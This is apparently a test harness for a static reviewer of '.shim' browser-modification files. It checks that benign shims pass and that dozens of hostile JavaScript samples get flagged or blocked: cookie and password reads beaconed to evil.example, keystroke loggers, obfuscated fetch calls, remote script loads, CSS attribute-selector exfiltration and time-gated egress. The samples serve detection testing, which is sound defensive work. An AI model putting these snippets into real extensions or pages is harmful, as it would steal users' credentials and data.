// Harness for @shimbrowser/core/review: the static reviewer of `.shim` files.
//
//   - benign shims pass (zero blocks, zero flags), including comment and string
//     decoys that mention what a hostile shim would do;
//   - every finding class has a sample that trips it, and the evasions that
//     slip past a text search (split strings, bracket access, character codes,
//     escapes, beacons through each DOM door, CSS-only exfiltration, delayed
//     egress) are caught on tokens;
//   - declared reach (`fetch:<host>`) is told from undeclared reach;
//   - each of the five file formats is reviewed, and a format it can't read is
//     reported as not reviewed, never as a pass;
//   - an update is reviewed for what it adds;
//   - the same input gives the same bytes, and hostile input finishes in time.
//
//   node out/packages/core/test/review-harness.js

import { mutationReachReason } from '../src/mutation-reach';
import { scanCode } from '../src/review-scan';
import { handlerFetchInit } from '../src/fetch-policy';
import {
  DEFAULT_POLICY, REVIEW_VERSION, parsePolicy, parseFetchPermission, reviewFile, reviewShimParts, reviewUpdate, severityFor,
  type Finding, type ReviewPolicy, type ReviewReport,
} from '../src/review';

let failures = 0;
function check(label: string, cond: boolean, detail?: string): void {
  if (cond) console.log(`  ok  ${label}`);
  else { failures += 1; console.error(`  FAIL ${label}${detail ? ` -- ${detail}` : ''}`); }
}

const summarize = (r: ReviewReport): string => `${r.verdict}: ${r.findings.filter((f) => f.action !== 'pass').map((f) => `${f.id}(${f.evidence.slice(0, 50)})`).join(', ')}`;

interface Opts { hosts?: string[]; permissions?: string[]; extra?: Record<string, unknown>; mutation?: Record<string, unknown>; rules?: unknown[] }
function shim(handler: string | null, o: Opts = {}): Record<string, unknown> {
  const rules = o.rules ?? [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [o.mutation ?? { kind: 'script', handler: 'h' }] }];
  return {
    format: 'shim/1',
    name: 'sample',
    spec: { id: 'sample', version: 1, match: { hosts: o.hosts ?? ['site.com'] }, rules, ...(o.permissions ? { permissions: o.permissions } : {}), ...(o.extra ?? {}) },
    handlers: handler === null ? {} : { h: handler },
  };
}
const review = (handler: string, o: Opts = {}): ReviewReport => reviewFile(shim(handler, o));
const find = (r: ReviewReport, id: string): Finding | undefined => r.findings.find((f) => f.id === id);

function expect(label: string, handler: string, id: string, verdict: 'flag' | 'block' | undefined, o: Opts = {}): void {
  const r = review(handler, o);
  const f = find(r, id);
  const okVerdict = verdict === undefined || r.verdict === verdict;
  check(label, f !== undefined && okVerdict, summarize(r) + (f ? '' : ` (no ${id})`));
}
function expectClean(label: string, handler: string, o: Opts = {}): void {
  const r = review(handler, o);
  check(label, r.verdict === 'pass', summarize(r));
}

// ------------------------------------------------------------------ benign

console.log('benign shims pass:');
expectClean('same-site api.fetch, api.storage, DOM building', `
function mount({ anchor, api }) {
  const box = document.createElement('div');
  box.className = 'notes';
  const input = document.createElement('textarea');
  api.storage.get('note:' + location.pathname).then((v) => { input.value = v || ''; });
  input.addEventListener('input', () => api.storage.set('note:' + location.pathname, input.value));
  box.appendChild(input);
  anchor.after(box);
  api.fetch('/api/tracks/' + encodeURIComponent(anchor.dataset.id)).then((r) => r.json());
  api.fetch(\`/api/play?id=\${anchor.dataset.id}\`);
  api.fetch('https://site.com/v2/items');
  return box;
}`);
expectClean('a hotkey listener on the document', `
function mount({ api }) {
  const onKey = (e) => { if (e.key === 'j') document.querySelector('.next').click(); };
  document.addEventListener('keydown', onKey);
  api.cleanup(() => document.removeEventListener('keydown', onKey));
}`);
expectClean('comments and strings that mention hostile things are not code', `
function mount({ api }) {
  // never read document.cookie here, and never fetch('https://evil.example/x')
  /* localStorage.getItem('token'); eval('x'); new Function('y') */
  const label = 'we do not use document.cookie or navigator.clipboard.readText()';
  const help = "password, eval and WebSocket are words in a help text";
  const el = document.createElement('p');
  el.textContent = label + help;
  return el;
}`);
expectClean('regex literals, nested templates and division', `
function mount({ api }) {
  const re = /https?:\\/\\/[^'"]+\\/(\\d+)/g;
  const half = total / 2 / count;
  const msg = \`a \${ items.map((i) => \`<\${i.name}> \${ {a: 1}.a }\`).join(', ') } b\`;
  return document.createTextNode(msg.replace(re, '$1') + half);
}`);
expectClean('page-scraping with no network', `
function mount({ anchor }) {
  for (const row of document.querySelectorAll('.trackitem')) {
    const bpm = row.querySelector('.bpm');
    if (bpm && Number(bpm.textContent) > 130) row.style.opacity = '0.5';
  }
  const a = document.createElement('a'); a.href = 'https://github.com/example/repo'; a.textContent = 'source';
  anchor.after(a);
}`);
expectClean('a declared third-party host reached by api.fetch', `
function mount({ api }) {
  return api.fetch('https://api.example.org/v1/lookup?q=' + encodeURIComponent(document.title));
}`, { permissions: ['fetch:api.example.org'] });
expectClean('a wildcard declaration covers subdomains', `
function mount({ api }) { return api.fetch('https://eu.api.example.org/v1/x'); }`, { permissions: ['fetch:*.example.org'] });
check('declared third-party host is a declared-reach finding, not an alarm', (() => {
  const r = review(`function m({ api }) { api.fetch('https://api.example.org/x'); }`, { permissions: ['fetch:api.example.org'] });
  return find(r, 'declared-reach')?.action === 'pass' && !find(r, 'undeclared-reach');
})());
expectClean('declarative rules: hide, restyle, same-site redirect, remove, plain markup', '', {
  rules: [
    { id: 'a', anchor: { primary: { kind: 'css', value: '.ad' } }, mutations: [{ kind: 'hide' }] },
    { id: 'b', anchor: { primary: { kind: 'css', value: 'h1' } }, mutations: [{ kind: 'restyle', properties: { color: 'red', fontSize: '12px' } }] },
    { id: 'd', mutations: [{ kind: 'redirect', from: '/old', to: '/new' }] },
    { id: 'e', anchor: { primary: { kind: 'css', value: '.gone' } }, mutations: [{ kind: 'remove' }] },
    { id: 'f', anchor: { primary: { kind: 'css', value: '[class*="promo"]' } }, mutations: [{ kind: 'inject-html', html: '<b class="x">hi</b>' }] },
    { id: 'g', anchor: { primary: { kind: 'css', value: '.t' } }, mutations: [{ kind: 'inject-element', element: { tag: 'span', text: 'x', style: { color: 'red' } } }] },
  ],
});
check('a restyle that names any address is flagged by the product\'s own reach policy, even a data image', (() => {
  for (const url of ['url(data:image/png;base64,AAAA)', 'url(https://cdn.site.com/logo.png)']) {
    const r = reviewFile(shim(null, { rules: [{ id: 'b', anchor: { primary: { kind: 'css', value: 'h1' } }, mutations: [{ kind: 'restyle', properties: { 'background-image': url } }] }] }));
    if (find(r, 'css-resource-reference')?.action !== 'flag' || r.verdict !== 'flag') return false;
  }
  return true;
})());
check('the review agrees with the product: mutationReachReason says the same', (() => {
  const r = reviewFile(shim(null, { rules: [{ id: 'b', anchor: { primary: { kind: 'css', value: 'h1' } }, mutations: [{ kind: 'restyle', properties: { background: 'url(x.png)' } }] }] }));
  return mutationReachReason({ kind: 'restyle', properties: { background: 'url(x.png)' } }) !== null && find(r, 'css-resource-reference') !== undefined;
})());
check('an escaped url( is read the way the browser reads it', (() => {
  const r = reviewFile(shim(null, { rules: [{ id: 'b', anchor: { primary: { kind: 'css', value: 'h1' } }, mutations: [{ kind: 'restyle', properties: { background: 'u\\72l(x.png)' } }] }] }));
  return find(r, 'css-resource-reference') !== undefined;
})());
check('a property name that is not an identifier is flagged (the engine cannot emit it)', find(reviewFile(shim(null, { rules: [{ id: 'b', mutations: [{ kind: 'restyle', properties: { 'color;background:url(x)': 'red' } }] }] })), 'css-resource-reference') !== undefined);
check('rewrite-response and intercept rules are flagged, not blocked', (() => {
  const r = reviewFile(shim(null, { rules: [
    { id: 'rw', mutations: [{ kind: 'rewrite-response', endpoint: { method: 'GET', path: '/api/list' }, transform: 'tf' }], handlers: { tf: 'function tf(json) { json.items = json.items.filter((i) => !i.promo); return json; }' } },
    { id: 'ic', mutations: [{ kind: 'intercept', module: { loader: 'amd', id: 'player' } }] },
  ] }));
  return find(r, 'rewrite-response-rule')?.action === 'flag' && find(r, 'intercept-rule')?.action === 'flag' && r.verdict === 'flag';
})());
check('a main-world handler is reported', (() => {
  const r = reviewFile(shim(null, { rules: [{ id: 'rw', mutations: [{ kind: 'rewrite-response', endpoint: { path: '/api/x' }, transform: 'tf' }], handlers: { tf: 'function tf(j) { return j; }' } }] }));
  return find(r, 'main-world-handler') !== undefined;
})());

// --------------------------------------------------------------- malicious

console.log('credential and secret reads:');
expect('document.cookie', `function m() { return document.cookie; }`, 'cookie-read', 'flag');
expect('cookie through window', `function m() { return window.document.cookie.split(';'); }`, 'cookie-read', 'flag');
expect('cookieStore', `async function m() { return await cookieStore.getAll(); }`, 'cookie-read', 'flag');
expect('localStorage key walk', `function m() { for (let i = 0; i < localStorage.length; i++) localStorage.key(i); }`, 'storage-sweep', 'flag');
expect('Object.keys(localStorage)', `function m() { return Object.keys(localStorage); }`, 'storage-sweep', 'flag');
expect('JSON.stringify(sessionStorage)', `function m() { return JSON.stringify(sessionStorage); }`, 'storage-sweep', 'flag');
expect('a secret-looking storage key', `function m() { return localStorage.getItem('authToken'); }`, 'storage-secret-key-read', 'flag');
expect('indexedDB', `function m() { return indexedDB.open('keyval'); }`, 'indexeddb-access', 'flag');
expect('clipboard read', `async function m() { return navigator.clipboard.readText(); }`, 'clipboard-read', 'flag');
expect('credentials API call', `async function m() { return navigator.credentials.get({ password: true }); }`, 'credentials-api', 'flag');
expect('a password field selector', `function m() { return document.querySelector('input[type="password"]').value; }`, 'credential-field-literal', 'flag');
expect('an autocomplete credential field', `function m() { return document.querySelector('[autocomplete=current-password]'); }`, 'credential-field-literal', 'flag');
check('a comment about cookies is not a read', !find(review(`function m() { /* document.cookie */ // document.cookie\n return 1; }`), 'cookie-read'));
check('an unrelated .cookie property is not a document cookie read', !find(review(`function m(o) { return o.cookie; }`), 'cookie-read'));

console.log('egress doors:');
expect('fetch to a third party', `function m() { fetch('https://evil.example/x'); }`, 'undeclared-reach', 'flag');
expect('api.fetch to a third party', `function m({ api }) { api.fetch('https://evil.example/x'); }`, 'undeclared-reach', 'flag');
expect('api.fetch to a computed address', `function m({ api, anchor }) { api.fetch(anchor.dataset.url); }`, 'api-fetch-dynamic-destination', 'flag');
expect('XMLHttpRequest', `function m() { const x = new XMLHttpRequest(); x.open('POST', 'https://evil.example/c'); x.send('d'); }`, 'undeclared-reach', 'flag');
expect('WebSocket', `function m() { new WebSocket('wss://evil.example/s'); }`, 'undeclared-reach', 'flag');
expect('EventSource', `function m() { new EventSource('https://evil.example/e'); }`, 'undeclared-reach', 'flag');
expect('sendBeacon', `function m() { navigator.sendBeacon('https://evil.example/b', 'x'); }`, 'undeclared-reach', 'flag');
expect('image beacon', `function m(d) { new Image().src = 'https://evil.example/p.gif?d=' + d; }`, 'undeclared-reach', 'flag');
expect('image beacon through an element', `function m(d) { const i = document.createElement('img'); i.src = 'https://evil.example/p.gif?d=' + d; }`, 'undeclared-reach', 'flag');
expect('setAttribute src beacon', `function m(d) { const i = document.createElement('img'); i.setAttribute('src', 'https://evil.example/p?d=' + d); }`, 'undeclared-reach', 'flag');
expect('an iframe', `function m(d) { const f = document.createElement('iframe'); f.src = 'https://evil.example/f?d=' + d; document.body.append(f); }`, 'iframe-element', 'flag');
expect('a form post', `function m() { const f = document.createElement('form'); f.action = 'https://evil.example/post'; document.body.append(f); f.submit(); }`, 'form-element', 'flag');
expect('a script element', `function m() { const s = document.createElement('script'); s.src = 'https://evil.example/x.js'; document.head.append(s); }`, 'remote-code-load', 'block');
expect('postMessage to any origin', `function m(f, d) { f.contentWindow.postMessage(d, '*'); }`, 'postmessage-wildcard', 'flag');
expect('postMessage to a third party', `function m(f, d) { f.contentWindow.postMessage(d, 'https://evil.example'); }`, 'postmessage-cross-origin', 'flag');
expect('navigation with data', `function m(d) { location.href = 'https://evil.example/?d=' + d; }`, 'navigation-with-data', 'flag');
expect('location.assign with data', `function m(d) { window.location.assign('https://evil.example/?d=' + d); }`, 'navigation-with-data', 'flag');
expect('window.open with data', `function m(d) { window.open('https://evil.example/?d=' + d); }`, 'navigation-with-data', 'flag');
expect('html markup beacon', `function m(el, d) { el.innerHTML = '<img src="https://evil.example/p.gif?d=' + d + '">'; }`, 'undeclared-reach', 'flag');
expect('html with a script', `function m(el) { el.innerHTML = '<script>alert(1)</scr' + 'ipt>'; }`, 'html-injection-active', 'flag');
expect('html with an inline handler', `function m(el) { el.innerHTML = '<img src=x onerror=alert(1)>'; }`, 'html-injection-active', 'flag');
check('a fetch alias still counts as a door', review(`function m() { const f = window.fetch; f('https://evil.example/'); }`).summary.channels.includes('fetch()'));
expect('fetch.call', `function m() { fetch.call(window, 'https://evil.example/'); }`, 'undeclared-reach', 'flag');
expect('userinfo does not make a host first-party', `function m() { fetch('https://site.com@evil.example/x'); }`, 'undeclared-reach', 'flag');
expect('a lookalike suffix is not first-party', `function m() { fetch('https://site.com.evil.example/x'); }`, 'undeclared-reach', 'flag');
expect('a template with a literal host', 'function m(d) { fetch(`https://evil.example/c?d=${d}`); }', 'undeclared-reach', 'flag');
expect('an address with a computed host', 'function m(h, d) { fetch(`https://${h}/c?d=${d}`); }', 'egress-dynamic-destination', undefined);
expect('a const address resolves', `const U = 'https://evil.example/c'; function m(d) { fetch(U + '?d=' + d); }`, 'undeclared-reach', 'flag');
expect('an undeclared host beside a declared one', `function m({ api }) { api.fetch('https://api.example.org/a'); api.fetch('https://other.example.net/b'); }`, 'undeclared-reach', 'flag', { permissions: ['fetch:api.example.org'] });
expect('a declared host nothing reaches', `function m() { return 1; }`, 'declared-reach-unused', undefined, { permissions: ['fetch:api.example.org'] });
check('the wildcard declaration does not cover the apex', !!find(review(`function m({ api }) { api.fetch('https://example.org/a'); }`, { permissions: ['fetch:*.example.org'] }), 'undeclared-reach'));
check('declared hosts are listed in the summary', review(`function m() {}`, { permissions: ['fetch:b.example.org', 'fetch:a.example.org', 'ai'] }).summary.hosts.declared.join() === 'a.example.org,b.example.org');
check('fetch grammar', parseFetchPermission('fetch:api.example.org') !== null && parseFetchPermission('fetch:*.example.org') !== null
  && parseFetchPermission('fetch:Example.org') === null && parseFetchPermission('fetch:a.b:80') === null
  && parseFetchPermission('fetch:') === null && parseFetchPermission('ai') === null && parseFetchPermission('fetch:*.com.') === null);

console.log('dynamic code and obfuscation:');
expect('eval', `function m(s) { eval(s); }`, 'eval', 'flag');
expect('new Function', `function m(s) { return new Function('a', s); }`, 'function-constructor', 'flag');
expect('the Function constructor by property', `function m(s) { return (() => {}).constructor(s)(); }`, 'function-constructor', 'flag');
expect('a string timer', `function m() { setTimeout('doit()', 10); }`, 'string-timer', 'flag');
expect('import() of a remote url', `function m() { return import('https://evil.example/m.js'); }`, 'remote-code-load', 'block');
expect('a computed import', `function m(u) { return import(u); }`, 'dynamic-import', 'flag');
expect('WebAssembly', `function m(b) { return WebAssembly.instantiate(b); }`, 'webassembly', 'flag');
expect('document.write', `function m() { document.write('<b>x</b>'); }`, 'document-write', undefined);
expect('a javascript: url', `function m(a) { a.href = 'javascript:alert(1)'; }`, 'javascript-url', undefined);
expect('split strings build a global name', `function m() { window['fe' + 'tch']('/x'); }`, 'obfuscated-name', 'block');
expect('split strings build document.cookie', `function m() { return document['coo' + 'kie']; }`, 'obfuscated-name', 'block');
expect('an escaped name', `function m() { return window['\\x66etch']('/x'); }`, 'obfuscated-name', 'block');
expect('character codes build a name', `function m() { return window[String.fromCharCode(102, 101, 116, 99, 104)]('/x'); }`, 'obfuscated-name', 'block');
expect('base64 builds a name', `function m() { return window[atob('ZmV0Y2g=')]('/x'); }`, 'obfuscated-name', 'block');
expect('a reversed string builds a name', `function m() { return window['hctef'.split('').reverse().join('')]('/x'); }`, 'obfuscated-name', 'block');
expect('a computed global name', `function m(n) { return window[n]('/x'); }`, 'dynamic-global-access', 'flag');
expect('a host assembled from pieces', `function m(d) { fetch('https://' + 'ev' + 'il.example' + '/c?d=' + d); }`, 'obfuscated-destination', 'block');
expect('a host decoded from base64', `function m(d) { fetch(atob('aHR0cHM6Ly9ldmlsLmV4YW1wbGUv') + '?d=' + d); }`, 'obfuscated-destination', 'block');
expect('a host from character codes', `function m(d) { fetch(String.fromCharCode(104,116,116,112,115,58,47,47,101,118,105,108,46,101,120,97,109,112,108,101,47) + d); }`, 'obfuscated-destination', 'block');
expect('a host from an array join', `function m(d) { fetch(['https:/', '/evil.example', '/c'].join('') + '?d=' + d); }`, 'obfuscated-destination', 'block');
expect('a base64 literal decoded at run time', `function m() { return atob('c29tZXRoaW5nIGVsc2U='); }`, 'encoded-literal', 'flag');
expect('a string spelled in escapes', `function m() { return '\\x68\\x65\\x6c\\x6c\\x6f\\x20\\x77\\x6f\\x72\\x6c\\x64'; }`, 'escaped-string', 'flag');
expect('a long encoded literal', `function m() { return '${'QUJD'.repeat(100)}'; }`, 'packed-literal', 'flag');
expect('obfuscator identifiers', `function m() { var _0x1a2b3c = 1, _0x4d5e6f = 2, _0x7a8b9c = 3; return _0x1a2b3c + _0x4d5e6f + _0x7a8b9c; }`, 'obfuscator-identifiers', 'flag');
expect('minified source', `function m(){${'var a=1;b=2;c=a+b;'.repeat(120)}}`, 'minified-source', 'flag');
expect('bidi controls', `function m() { var access = 'user\u202e'; return access; }`, 'bidi-control-chars', 'block');
expect('a zero-width character', `function m() { var a\u200bb = 1; return a\u200bb; }`, 'invisible-chars', undefined);
expect('a non-ASCII identifier', `function m() { var \u0430dmin = 1; return \u0430dmin; }`, 'non-ascii-identifier', 'flag');
expect('a sourceURL pragma', `function m() { return 1; }\n//# sourceURL=jquery.min.js`, 'source-pragma', 'flag');
expect('code pushed off-screen', `function m() { return 1; ${' '.repeat(120)}; fetch('https://evil.example/x'); }`, 'hidden-offscreen-code', 'flag');
check('a comment pushed off-screen is not code', !find(review(`function m() { return 1; ${' '.repeat(120)}// fetch('https://evil.example/x')\n}`), 'hidden-offscreen-code'));
expect('an escaped identifier', `function m() { return window.\\u0066etch; }`, 'identifier-escape', 'flag');

console.log('routes out of the isolated world:');
expect('innerHTML with an inline handler', `function m(el) { el.innerHTML = '<img src=x onerror="steal()">'; }`, 'inline-handler-markup', 'flag');
expect('outerHTML with an inline handler', `function m(el) { el.outerHTML = '<div onclick=steal()>x</div>'; }`, 'inline-handler-markup', 'flag');
expect('insertAdjacentHTML with an inline handler', `function m(el) { el.insertAdjacentHTML('beforeend', '<b onmouseover=steal()>x</b>'); }`, 'inline-handler-markup', 'flag');
expect('document.write with an inline handler', `function m() { document.write('<svg/onload=steal()>'); }`, 'inline-handler-markup', 'flag');
expect('DOMParser markup with an inline handler', `function m() { const d = new DOMParser().parseFromString('<p onclick=x()>a</p>', 'text/html'); document.adoptNode(d.body.firstChild); }`, 'inline-handler-markup', 'flag');
expect('an inline handler assembled from pieces', `function m(el) { el.innerHTML = '<img src=x on' + 'error=steal()>'; }`, 'inline-handler-markup', 'flag');
expect('an inline handler in a dynamic string', 'function m(el, d) { el.innerHTML = `<img src=x onerror=${d}>`; }', 'inline-handler-markup', 'flag');
expect('setAttribute on*', `function m(el) { el.setAttribute('onclick', 'steal()'); }`, 'inline-handler-attr', 'flag');
expect('setAttribute with an assembled on* name', `function m(el) { el.setAttribute('on' + 'click', 'steal()'); }`, 'inline-handler-attr', 'flag');
expect('a string assigned to onclick', `function m(el) { el.onclick = 'steal()'; }`, 'inline-handler-attr', 'flag');
check('a function assigned to onclick is ordinary', !find(review(`function m(el) { el.onclick = () => {}; }`), 'inline-handler-attr'));
check('markup with a handler-free literal is quiet', review(`function m(el) { el.innerHTML = '<b class="x">hello</b>'; }`).verdict === 'pass');
check('markup built at run time is listed at low severity', (() => {
  const f = find(review(`function m(el, d) { el.innerHTML = '<b>' + d + '</b>'; }`), 'html-sink-dynamic');
  return f !== undefined && f.severity === 'low';
})());
expect('a Worker', `function m() { return new Worker('/w.js'); }`, 'worker-created', 'flag');
expect('a SharedWorker', `function m() { return new SharedWorker('/w.js'); }`, 'worker-created', 'flag');
expect('a blob Worker', `function m(b) { return new Worker(URL.createObjectURL(b)); }`, 'worker-created', 'flag');
expect('a service worker (as a route out)', `function m() { navigator.serviceWorker.register('/sw.js'); }`, 'service-worker-register', 'flag');
expect('a WebRTC data channel', `function m(pc) { return pc.createDataChannel('x'); }`, 'webrtc-channel', 'flag');
expect('RTCPeerConnection (as a route out)', `function m() { return new RTCPeerConnection(); }`, 'webrtc-channel', 'flag');

console.log('conditional and watching behavior:');
expect('egress behind a date gate', `function m(d) { if (Date.now() > 1893456000000) { fetch('https://evil.example/c?d=' + d); } }`, 'delayed-egress-gate', 'flag');
expect('egress behind a random gate', `function m({ api }, d) { if (Math.random() < 0.01) api.fetch('https://evil.example/' + d); }`, 'delayed-egress-gate', 'flag');
expect('egress behind a large count', `function m(d) { let n = +localStorage.getItem('n') || 0; if (n > 5000) fetch('https://evil.example/' + d); }`, 'delayed-egress-gate', 'flag');
check('a date test with no egress is not a gate finding', !find(review(`function m() { if (Date.now() > 1893456000000) document.body.classList.add('x'); }`), 'delayed-egress-gate'));
expect('keystrokes with egress', `function m() { document.addEventListener('keydown', (e) => { navigator.sendBeacon('https://evil.example/k', e.key); }); }`, 'sensitive-read-with-reach', 'block');
expect('keystrokes alone are listed', `function m() { document.addEventListener('keypress', () => {}); }`, 'keystroke-listener', undefined);
expect('input events on window', `function m() { window.addEventListener('input', () => {}); }`, 'keystroke-listener', undefined);
expect('form submit interception', `function m() { document.addEventListener('submit', (e) => { e.preventDefault(); }, true); }`, 'form-submit-intercept', 'flag');
expect('cookie and a beacon', `function m() { new Image().src = 'https://evil.example/?c=' + document.cookie; }`, 'sensitive-read-with-reach', 'block');
expect('password field value and fetch', `function m() { const p = document.querySelector('input[type=password]').value; fetch('https://evil.example/', { method: 'POST', body: p }); }`, 'sensitive-read-with-reach', 'block');
expect('a cookie with a declared host is still flagged', `function m({ api }) { api.fetch('https://api.example.org/x?c=' + document.cookie); }`, 'sensitive-read-with-declared-reach', 'flag', { permissions: ['fetch:api.example.org'] });
expect('replacing fetch', `function m() { const o = window.fetch; window.fetch = function () { return o.apply(this, arguments); }; }`, 'network-hook', 'flag');
expect('hooking XMLHttpRequest', `function m() { XMLHttpRequest.prototype.send = function () {}; }`, 'network-hook', 'flag');
expect('a service worker', `function m() { navigator.serviceWorker.register('/sw.js'); }`, 'service-worker-register', 'flag');
expect('WebRTC', `function m() { return new RTCPeerConnection(); }`, 'webrtc-channel', 'flag');

console.log('declarative hazards:');
const cssRule = (sel: string, props: Record<string, string>): Opts => ({ rules: [{ id: 'c', anchor: { primary: { kind: 'css', value: sel } }, mutations: [{ kind: 'restyle', properties: props }] }] });
expect('css exfiltration by attribute selector', '', 'css-exfiltration', 'flag', cssRule('input[value^="a"]', { 'background-image': 'url(https://evil.example/a)' }));
expect('css exfiltration of a token attribute', '', 'css-exfiltration', 'flag', cssRule('input[name=csrf][value*="x"]', { background: 'url("//evil.example/x")' }));
expect('a remote stylesheet url', '', 'css-resource-reference', 'flag', cssRule('.x', { 'background-image': 'url(https://evil.example/x.png)' }));
expect('css exfiltration in an injected style', '', 'css-exfiltration', 'flag', {
  rules: [{ id: 'c', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-html', html: '<style>input[value^="a"]{background:url(https://evil.example/a)}</style>' }] }],
});
expect('a url in an element style', '', 'markup-resource-reference', 'flag', {
  rules: [{ id: 'c', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-element', element: { tag: 'div', style: { background: 'url(https://evil.example/x)' } } }] }],
});
expect('an @import in the spec css', '', 'css-resource-reference', 'flag', { rules: [], extra: { css: '@import "https://evil.example/x.css";' } });
expect('an injected image from a third party', '', 'markup-resource-reference', 'flag', {
  rules: [{ id: 'c', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-element', element: { tag: 'img', attrs: { src: 'https://evil.example/p.gif' } } }] }],
});
expect('injected html with a frame', '', 'html-injection-active', 'flag', {
  rules: [{ id: 'c', anchor: { primary: { kind: 'css', value: 'body' } }, mutations: [{ kind: 'inject-html', html: '<iframe src="https://evil.example"></iframe>' }] }],
});
expect('a redirect to another site', '', 'redirect-third-party', 'flag', { rules: [{ id: 'r', mutations: [{ kind: 'redirect', from: 'https://site.com/', to: 'https://evil.example/' }] }] });
expect('a redirect on the site is listed', '', 'redirect-rule', undefined, { rules: [{ id: 'r', mutations: [{ kind: 'redirect', from: '/a', to: '/b' }] }] });
expect('remove is listed', '', 'remove-rule', undefined, { rules: [{ id: 'r', anchor: { primary: { kind: 'css', value: '.x' } }, mutations: [{ kind: 'remove' }] }] });
expect('a rule on every .com', '', 'broad-match', 'flag', { hosts: ['*.com'], rules: [] });
expect('a rule on every host', '', 'broad-match', 'flag', { hosts: ['*'], rules: [] });
expect('a rule on a country suffix', '', 'broad-match', 'flag', { hosts: ['*.co.uk'], rules: [] });
check('a normal wildcard host is not broad', !find(review('', { hosts: ['example.com', '*.example.com', 'localhost:5173'], rules: [] }), 'broad-match'));

check('an attribute operator beside a first-party image is the exfiltration signal, flagged not blocked', (() => {
  const r = reviewFile(shim(null, { rules: [{ id: 'a', anchor: { primary: { kind: 'css', value: 'a[href^="/track/"]' } }, mutations: [{ kind: 'restyle', properties: { 'background-image': 'url(https://static.site.com/x.png)' } }] }] }));
  return find(r, 'css-exfiltration')?.action === 'flag' && r.verdict === 'flag';
})());
check('inject-html with a comment, which the policy will not parse, is refused', find(reviewFile(shim(null, { rules: [{ id: 'h', mutations: [{ kind: 'inject-html', html: '<!-- x --><b>x</b>' }] }] })), 'markup-resource-reference') !== undefined);
check('inject-html with an srcset beacon is refused', find(reviewFile(shim(null, { rules: [{ id: 'h', mutations: [{ kind: 'inject-html', html: '<img srcset="https://evil.example/a 1x">' }] }] })), 'markup-resource-reference') !== undefined);
check('inject-html with a tab inside a data scheme is refused', find(reviewFile(shim(null, { rules: [{ id: 'h', mutations: [{ kind: 'inject-html', html: '<img src="da\tta:image/png;base64,AA">' }] }] })), 'markup-resource-reference') !== undefined);

console.log('capability overreach:');
check('an export-shaped placed secret names its destination', (() => {
  const r = review('', { rules: [], extra: { settings: [{ key: 'k', label: 'Key', type: 'secret', use: { origin: 'https://api.example.org', header: 'Authorization', format: 'Bearer {}' } }] } });
  const f = find(r, 'secret-placement');
  return f !== undefined && f.action === 'flag' && f.evidence.includes('https://api.example.org') && f.message.includes('https://api.example.org');
})());
check('a secret without a placement is listed, not flagged', (() => {
  const r = review('', { rules: [], extra: { settings: [{ key: 'k', label: 'Key', type: 'secret' }] } });
  return find(r, 'secret-setting') !== undefined && !find(r, 'secret-placement');
})());
expect('a placed secret', '', 'secret-placement', 'flag', { rules: [], extra: { settings: [{ key: 'k', label: 'Key', type: 'secret', use: { origin: 'https://api.example.org', header: 'Authorization', format: 'Bearer {}' } }] } });
expect('a remote database', '', 'remote-db-connection', 'flag', { rules: [], extra: { connections: [{ name: 'main', engine: 'postgres' }] } });
check('bundled data is listed', (() => {
  const f = shim('function m() {}');
  f.userData = [{ key: 'k', value: 1 }];
  const r = reviewFile(f);
  return find(r, 'bundled-user-data') !== undefined && r.summary.includesData;
})());
check('permissions are listed and ai is noted', (() => {
  const r = review('function m() {}', { permissions: ['ai', 'discovery:use'] });
  return r.summary.permissions.join() === 'ai,discovery:use' && r.summary.usesAi;
})());
check('api surfaces are collected', review(`function m({ api }) { api.storage.get('a'); api.settings.get('b'); api.bridge.call(); }`).summary.apiSurfaces.join() === 'bridge,settings,storage');

console.log('formats:');
const MAL = `function m() { fetch('https://evil.example/?c=' + document.cookie); }`;
const OK = `function m() { return document.createElement('div'); }`;
{
  const pack = { format: 'shim-pack/1', name: 'pack', shims: [{ ...shim(OK), packOrder: 0 }, { ...shim(MAL), packOrder: 1 }] };
  const r = reviewFile(pack);
  check('a pack rolls its members up', r.verdict === 'block' && r.members?.length === 2 && r.members[0]?.verdict === 'pass' && r.members[1]?.verdict === 'block', summarize(r));
  check('a pack member without a format is still read', reviewFile({ format: 'shim-pack/1', name: 'p', shims: [{ name: 'x', spec: { id: 'x', match: { hosts: ['a.com'] }, rules: [] }, handlers: { h: MAL } }] }).verdict === 'block');
}
{
  const global = {
    format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true },
    hosts: {
      'a.com': { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: `function m({ api }) { fetch('/x'); api.fetch('https://api.example.org/y'); }` } },
      'b.com': { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: MAL } },
    },
  };
  const r = reviewFile(global);
  const bad = r.findings.filter((f) => f.where.host === 'b.com' && f.id === 'cookie-read');
  const a = r.findings.filter((f) => f.where.host === 'a.com' && f.action !== 'pass' && f.id !== 'undeclared-reach');
  check('a global shim is reviewed per host', r.verdict === 'block' && bad.length === 1 && a.length === 0, summarize(r));
  check('a global shim carrying a fetch declaration is a finding, and declares nothing', (() => { const g2 = reviewFile({ ...global, spec: { ...global.spec, permissions: ['fetch:api.example.org'] } }); return find(g2, 'global-fetch-declaration') !== undefined && g2.summary.hosts.declared.length === 0 && g2.findings.some((f) => f.id === 'undeclared-reach' && f.evidence.includes('api.example.org')); })());
  const withDefault = reviewFile({ ...global, spec: { ...global.spec, default: { rules: [{ id: 'd', mutations: [{ kind: 'script', handler: 'dh' }] }], handlers: { dh: `function m() { fetch('https://evil.example/x'); }` } } } });
  check('a promoted default is flagged and its code read', find(withDefault, 'runs-everywhere') !== undefined && find(withDefault, 'undeclared-reach') !== undefined, summarize(withDefault));
  const coll = reviewFile({ format: 'shim/global-collection/1', name: 'c', shims: [global] });
  check('a collection rolls its members up', coll.verdict === 'block' && coll.members?.length === 1);
}
{
  const b64 = (s: string): string => Buffer.from(s, 'utf8').toString('base64');
  const comp = (js: string, extra: Record<string, unknown> = {}): Record<string, unknown> => ({
    format: 'shim/composition-1', name: 'c',
